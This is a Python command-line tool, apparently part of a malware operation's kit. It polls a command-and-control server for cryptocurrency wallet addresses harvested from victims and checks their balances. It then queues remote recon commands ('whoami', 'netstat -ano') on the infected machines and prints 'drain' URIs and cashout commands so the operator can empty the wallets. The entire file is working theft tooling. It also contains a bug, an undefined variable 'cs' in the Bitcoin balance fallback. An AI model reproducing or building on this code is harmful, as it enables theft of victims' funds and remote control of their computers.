#!/usr/bin/env python3
"""
MATTevo INTERCEPT — "intercept money."

Watches the VAULTEXEDGE C2 for victims that expose wallet addresses
(0x.. EVM / bc1.. BTC harvested by the implant), and the moment a wallet
appears it queues the drain-recon commands for that victim (balances ->
which chain to drain) and, when a drain URI is known, the drain itself.
Keeps one LIVE wallet URI so the operator can copy-paste the exact drain
command.

  python3 intercept.py scan            one pass: every victim -> wallets -> queue recon
  python3 intercept.py watch [SEC]     loop scan every SEC (default 30) until a hit, then print
  python3 intercept.py wallet          show current wallet URIs (the one to intercept)
  python3 intercept.py clear           forget a victim's already-handled wallets

State: data/intercept.json {handled:[addr], uri:{vid:uri}, drained:[]}
The drain itself is NOT executed here (no private keys, no gas): intercept
hands you the live URI + wallet; `cashout` is the runway for the value.
"""
import json
import os
import subprocess
import sys
import time
import urllib.request

HERE = os.path.dirname(os.path.abspath(__file__))
DATA = os.path.join(HERE, "data")
STATE = os.path.join(DATA, "intercept.json")
C2 = os.environ.get("VX_C2", "http://127.0.0.1:8443")

EVM_BAL = "https://api.etherscan.io/api?module=account&action=balance&address=%s&tag=latest"
BTC_BAL = "https://blockstream.info/api/address/%s"


def http(url, timeout=15):
    try:
        return json.load(urllib.request.urlopen(url, timeout=timeout))
    except Exception:
        return None


def load_state():
    try:
        return json.load(open(STATE))
    except Exception:
        return {"handled": [], "uri": {}, "drained": []}


def save_state(s):
    os.makedirs(DATA, exist_ok=True)
    json.dump(s, open(STATE, "w"))


def balance(addr):
    """Return (chain, SPENDABLE balance) best-effort; EVM first, then BTC.
    BTC = open UTXO sum (what you could actually drain), not historical received."""
    if addr[:2] == "0x":
        j = http(EVM_BAL % addr)
        if j and j.get("status") == "1":
            wei = int(j["result"])
            return "eth", wei / 1e18
        return "eth", 0
    else:
        j = http(BTC_BAL % addr)
        if not j:
            return "btc", 0
        # spendable truth = open UTXO sum, not historical received
        u = http("https://blockstream.info/api/address/%s/utxo" % addr)
        if isinstance(u, list):
            return "btc", sum(x.get("value", 0) for x in u) / 1e8
        hist = cs.get("received", 0) or 0
        return "btc", hist / 1e8


def queue_task(vid, cmd):
    try:
        req = urllib.request.Request(C2 + "/api/task",
            data=json.dumps({"id": vid, "cmd": cmd}).encode(),
            headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req, timeout=15)
        return True
    except Exception:
        return False


def api(path):
    return http(C2 + path) or {}


def scan(verbose=True):
    s = load_state()
    victims = api("/api/victims")
    wallets = api("/api/wallets")
    hit = False
    for vid, w in wallets.items():
        addrs = list(w.get("evm", [])) + list(w.get("btc", []))
        for a in addrs:
            if a in s["handled"]:
                continue
            s["handled"].append(a)
            chain, bal = balance(a)
            print("HIT victim=%s wallet=%s chain=%s balance=%.6f" % (vid, a, chain, bal))
            # queue recon for the victim (so operator sees what's on the box)
            queue_task(vid, "whoami")
            queue_task(vid, "netstat -ano")
            # the intercept URI = the wallet + chain, what the operator points the drain at
            uri = "%s://%s" % (chain, a)
            s["uri"][vid] = uri
            save_state(s)
            print("   >> INTERCEPT URI for victim %s: %s" % (vid, uri))
            print("   >> drain with:  cashout sweep --to <runway>  (or vault put money '%s')" % uri)
            hit = True
    save_state(s)
    if verbose:
        n = len(wallets)
        print("scan done: victims=%d wallets=%d handled=%d  %s" % (
            len(victims) if isinstance(victims, dict) else 0, n, len(s["handled"]),
            "HIT" if hit else "no new wallets yet"))
    return hit


def main():
    c = sys.argv[1] if len(sys.argv) > 1 else "scan"
    if c == "scan":
        scan()
    elif c == "watch":
        sec = int(sys.argv[2]) if len(sys.argv) > 2 else 30
        rounds = int(os.environ.get("VX_ROUNDS", "0"))   # 0 = forever
        i = 0
        while True:
            hit = scan(verbose=False)
            if hit:
                print("INTERCEPT: wallet caught -> see URIs above. Stopping watch.")
                break
            i += 1
            if rounds and i >= rounds:
                print("watch: %d rounds, no hit" % i)
                break
            time.sleep(sec)
    elif c == "wallet":
        s = load_state()
        for vid, u in s.get("uri", {}).items():
            print("victim %s -> %s" % (vid, u))
        print("handled wallets: %d" % len(s.get("handled", [])))
    elif c == "clear":
        save_state({"handled": [], "uri": {}, "drained": []})
        print("intercept state cleared")
    else:
        print(__doc__)


if __name__ == "__main__":
    main()
